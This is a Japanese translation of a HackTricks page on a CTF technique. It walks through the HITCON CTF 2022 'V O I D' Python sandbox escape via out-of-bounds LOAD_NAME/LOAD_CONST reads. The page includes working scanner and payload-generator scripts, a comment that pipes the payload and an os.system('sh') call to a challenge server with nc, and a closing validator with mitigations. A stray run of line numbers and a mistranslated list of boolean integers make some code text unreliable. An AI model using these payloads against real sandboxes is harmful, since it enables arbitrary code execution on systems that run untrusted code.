# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>LOAD_NAME / LOAD_CONST オペコードの範囲外読み取り

{{#include ../../../banners/hacktricks-training.md}}

このページは、SplitlineによるHITCON CTF 2022「V O I D」の元のwriteupとエクスプロイトチェーンを再構成したものです。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>要約 <a href="#tldr-2" id="tldr-2"></a>

`LOAD_NAME`または`LOAD_CONST`のオペランドは、意図的に短縮された`co_names`または`co_consts`タプルの範囲外を読み取ることがあります。このチャレンジでは、近くのエントリに`__getattribute__`のような有用な属性が含まれるまで、到達不能なダミー名を使います。<sup>[[1]](#references)</sup>

残りのペイロードでは、復元した名前を再利用してサンドボックスを脱出します。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>概要 <a href="#overview-1" id="overview-1"></a>

チャレンジのラッパーは短く、評価の前に式を1つコンパイルします。<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

入力はPythonコードオブジェクトにコンパイルされ、その後ラッパーは`co_consts`と`co_names`を空のタプルに置き換えてから`eval`を呼び出します。<sup>[[1]](#references)[[5]](#references)</sup>

生成された命令がこれらのテーブルのいずれかをインデックス参照すると、インタープリターがクラッシュしたり、ビルドによっては隣接するオブジェクトのポインターが露出したりする可能性があります。<sup>[[1]](#references)</sup>

### 範囲外読み取り <a href="#out-of-bound-read" id="out-of-bound-read"></a>

セグフォルトはどのように起こるのか？

`[a, b, c]`のようなリスト式では、コンパイラーはオペランドが連続した`LOAD_NAME`命令を生成します。<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

`co_names`を`()`に置き換えても、バイトコードには`LOAD_NAME 2`が残ります。そのため、チェックされないタプルアクセスは`IndexError`を送出せず、タプルの範囲外にあるポインターを取得する可能性があります。<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME`と`LOAD_CONST`がここでの基本プリミティブです。それぞれの整数オペランドが、`co_names`と`co_consts`内のエントリを選択します。<sup>[[1]](#references)[[2]](#references)</sup>

CPythonのディスパッチ処理では、`LOAD_CONST`は選択されたタプルのエントリを取得してプッシュします。リリースビルドでは、チェックなしのタプルアクセサーが使われます。<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

対象のインタープリターで`LOAD_NAME`のオペランドを増やしながら調べ、有用なエントリを特定します。Splitlineはチャレンジ環境で700を超えるオフセットに有用なエントリを確認しましたが、メモリ配置はビルドごとに異なります。周辺メモリの調査にはデバッガーが役立ちます。<sup>[[1]](#references)</sup>

### エクスプロイトの生成 <a href="#generating-the-exploit" id="generating-the-exploit"></a>

有用な名前が得られるオフセットを見つけたら、範囲外参照を到達不能な式に置き、到達可能な属性アクセスから同じ`co_names`スロットを参照します。<sup>[[1]](#references)</sup>

たとえば、オフセット5から`__getattribute__`が得られる場合は、偽の分岐で有用な参照を行いつつ、その名前をスロット5に保持します。<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> 復元するテキストは`__getattribute__`である必要はありません。ペイロードで機能する識別子であれば、どれでもそのスロットに配置できます。<sup>[[1]](#references)</sup>

逆アセンブル結果が示すように、コンパイラーは同じ名前が繰り返し現れる場合、`co_names`のスロットを再利用します。<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

`LOAD_ATTR`も`co_names`を通じて名前を解決するため、到達可能な分岐でもそのスロットを再利用できます。新しいCPythonバージョンでのパックされたオペランドについては、以下のバージョン別注記で説明します。<sup>[[1]](#references)[[2]](#references)</sup>

定数を使わずに、ブール式から小さな非負整数を生成できます。<sup>[[1]](#references)</sup>

- 0: いいえ \[\[]]
- 1: いいえ \[]
- 2: (いいえ \[]) + (いいえ \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>エクスプロイトスクリプト <a href="#exploit-script-1" id="exploit-script-1"></a>

元のエクスプロイトは、チャレンジの長さ制限内に収めるため、定数ではなく名前を使用していました。<sup>[[1]](#references)</sup>

このヘルパーは、空の `co_names` タプルを持つコードオブジェクトを構築し、候補となる名前のオフセットをスキャンします。<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

以下のジェネレーターは、復元したオフセットを名前に対応付け、ソースレベルのペイロードを生成します。<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

大まかに言うと、生成されたペイロードは関数のグローバル変数を取得し、`builtins` を復元して、`eval(input())` を呼び出します。<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>バージョンに関する注記と影響を受けるオペコード（Python 3.11～3.13）

- CPython 3.11～3.13では、命令は引き続き整数オペランドを使って、コードオブジェクトの定数テーブルと名前テーブルをインデックス指定します。どちらかのタプルが参照インデックスより短い場合、チェックされないアクセスによって隣接するオブジェクトポインターが読み取られ、クラッシュしたり、そのポインターが指す対象に対して操作したりする可能性があります。正確な挙動はインタープリターのビルドによって異なります。<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` と（3.12以降の）`RETURN_CONST consti` は `co_consts[consti]` を読み取ります。<sup>[[2]](#references)</sup>
  - 名前テーブルを直接使用する命令には、`LOAD_NAME`、`STORE_NAME`、`DELETE_NAME`、`STORE_GLOBAL`、`DELETE_GLOBAL`、`IMPORT_NAME`、`IMPORT_FROM`、`STORE_ATTR`、`DELETE_ATTR`、および（3.12以降の）`LOAD_FROM_DICT_OR_GLOBALS` があります。<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` と `LOAD_ATTR namei` は `co_names[namei >> 1]` を使用します。下位ビットは、文書化されているNULL／メソッドの挙動を制御します。（3.12以降の）`LOAD_SUPER_ATTR namei` は `co_names[namei >> 2]` を使用し、下位ビットに2つのフラグを格納します。<sup>[[2]](#references)</sup>
- Python 3.11以降では、命令間に隠し `CACHE` エントリーを追加する適応型／インラインキャッシュが導入されました。手作業でバイトコードを作成する場合は、`co_code` の構築時にこれらのエントリーを考慮する必要があります。<sup>[[2]](#references)</sup>

実際上の注意点：バイトコードのレイアウトと復元されるオフセットは、リリースとビルドによって異なります。この手法や生成したペイロードを使う前に、対象のCPythonバージョンでテストしてください。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>有用なOOBインデックスを素早くスキャンするヘルパー（3.11以降／3.12以降に対応）

高水準のソースではなく、バイトコードから直接興味深いオブジェクトを探したい場合は、最小限のコードオブジェクトを生成し、インデックスを総当たりで調べられます。以下のヘルパーは、対象インタープリターの `dis` メタデータに従ってインラインキャッシュを挿入します。<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

説明
- 名前を調べるには、`LOAD_CONST` を `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` に置き換え、対象オペコードに合わせてスタックの使用方法とパック済みオペランドを調整します。<sup>[[2]](#references)</sup>
- 必要に応じて、`EXTENDED_ARG` または複数バイトの `arg` を使って、255を超えるインデックスに到達できます。このヘルパーが出力するのはオペランドの下位バイトだけなので、より大きなインデックスには、生のバイト列を構築するか、複数回ロードする必要があります。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>バイトコードのみを使う最小限のRCEパターン（co_constsのOOB → builtins → eval/input）

builtinsモジュールとして解決される `co_consts` のインデックスを特定できれば、スタックを操作して `co_names` を使わずに `eval(input())` を再構築できます。公式のB01lers CTF 2024 `awpcode` 資料にも、同じOOB読み取りパターンが記載されています。<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

このスタックのみを使う方法は、チャレンジで `co_code` を直接制御できる一方、`co_consts=()` と `co_names=()` を強制される場合に有用です。ソースレベルの小細工を避けられ、バイトコードのスタック操作やタプルビルダーを使ってペイロードを小さくできます。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>サンドボックスの防御チェックと緩和策

信頼できないコードをコンパイルまたは評価する Python サンドボックスを作成する場合、バイトコードで使用されるタプルインデックスの範囲チェックを CPython に任せてはいけません。実行前にコードオブジェクトを検証してください。<sup>[[2]](#references)[[3]](#references)</sup>

実用的なバリデーター（co_consts/co_namesへの範囲外アクセスを拒否）。<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

追加の緩和策のアイデア
- 信頼できない入力に対して任意の `CodeType.replace(...)` を許可しないか、生成されたコードオブジェクトに厳格な構造チェックを追加してください。
- CPython の動作に依存するのではなく、OS レベルのサンドボックス（seccomp、ジョブオブジェクト、コンテナ）を使って、信頼できないコードを別プロセスで実行することを検討してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Splitline による HITCON CTF 2022 の解説「V O I D」（この手法の起源とエクスプロイトの概要）](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Python 3.13 `dis` ドキュメント（バイトコードのインデックス、パックされた名前オペランド、インラインキャッシュ）](https://docs.python.org/3.13/library/dis.html)
- [3] [CPython 3.13.5 のタプルアクセスマクロ（`GETITEM`）](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [B01lers CTF 2024 の `awpcode` チャレンジ解説（CygnusX）](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API：コードオブジェクト](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
